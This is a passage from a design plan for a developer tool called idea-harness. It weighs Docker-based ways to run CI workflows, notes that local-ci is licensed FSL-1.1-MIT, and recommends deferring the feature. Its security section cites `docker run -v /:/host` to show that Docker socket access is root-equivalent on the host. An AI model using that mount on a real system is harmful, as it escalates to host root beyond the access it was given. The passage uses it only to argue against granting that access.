4. **Docker-in-Docker** (`--privileged`) or a sysbox-style runtime.
5. **Bundle** local-ci (vendor or auto-download, as `milestone-8b-auto-download` does for agents).

**Security cost.** Every workable option gives the workflow access to a Docker daemon. Access to
the Docker socket is root-equivalent on the host (or on Docker Desktop's VM, which mounts the
user's home): any job can `docker run -v /:/host`. Option 3 moves nothing — the socket is the
boundary, not the container around the client. Option 4 needs `--privileged`, which is the same.
The workflows themselves are repository files: a change set can edit `.github/workflows/*.yml`,
and after approval those files define what runs with that access. It also needs network egress,
which the verify model allows today only for human-listed prepare and scanner commands. This
would be the largest privilege grant in the product by a wide margin, larger than the
unrestricted-egress agent executors.

**License.** local-ci's `LICENSE` is FSL-1.1-MIT (copyright 2026 RedwoodJS Inc). It allows any
"Permitted Purpose", i.e. anything except a "Competing Use" (making it available in a commercial
product that substitutes for it or offers substantially similar functionality), and each version
converts to MIT on its second anniversary. idea-harness is Apache-2.0.

- **Invoking** a copy the user installed (option 2): idea-harness does not redistribute it; the
  user's own use is the use. Low license exposure, but whether a commercial distribution of
  idea-harness that drives it is "substantially similar functionality" is a judgment for counsel,
  not this plan.
- **Bundling or auto-downloading** (option 5): redistribution. The FSL terms must travel with it,
  it cannot be offered under Apache-2.0, and the Competing Use restriction then binds downstream
  users of idea-harness for two years per version. Not compatible with shipping it as part of an
  Apache-2.0 product without legal review.

This is not legal advice; it records what the license text says.

**Recommendation: defer.** Do not build it now. Revisit only if users ask for "run my CI before I
approve" and only as option 2: user-installed, opt-in per project, triggered by a human after
approval, workflows read from the default branch rather than the change set, never bundled, and
documented in `docs/security-model.md` as a host-root-equivalent exception. A cheaper first step
that needs no Docker socket: let `verify` read the workflow files and list the commands they run,
so the user can copy the relevant ones into `verify.setup` or checks.

## 10. Open questions

1. **Exec relay latency.** Is option C fast enough on Docker Desktop for a large dev page, or does
   Phase 1 need option D? Measure before committing to the UI phase.
2. **Docker internal networks.** If D is needed: does an internal network on Docker Desktop and
   Colima really have no route to the host (`host.docker.internal`, the VM gateway)? Not verified.
3. **Companion services.** Should a later phase support a `preview.services` list (Postgres,
   Redis) in the same no-network namespace? It widens the attack surface only slightly, but adds
   lifecycle complexity.
4. **Capability cookie.** Should the "Open preview" link carry a one-time token that the proxy
   exchanges for a preview-scoped cookie, so other local users and processes cannot read the
   preview? It costs a cookie on `127.0.0.1` that other dev servers would also receive.
5. **`localhost` vs `127.0.0.1`.** Should the link use the host the daemon UI is *not* using, so
   cookies never cross? It helps only if the UI host is predictable.
6. **Preview for applied change sets.** Phase 4 needs a preview on the applied workspace; should
   that also be a user action ("preview the current workspace") outside verify?
7. **Event-type compatibility.** Does the UI tolerate an unknown event type, and is a new event a
   change `make enum-check` tracks?
8. **Revert history.** Does the event log record every change-set status transition, so revert
   rate survives a re-apply (§1)?
9. **Podman.** Is `docker exec -i` over Podman's Docker-compatible CLI byte-clean for WebSockets?

## 11. What this plan did not verify

No code was run. Not verified: exec relay latency; Docker's behavior for `-p` on internal
networks; host reachability from internal networks on Docker Desktop; whether the event log keeps
every status transition; how `quality-*` copies left by a crash are cleaned today; Podman
compatibility; whether the local-ci npm package carries the same license as the repository root.
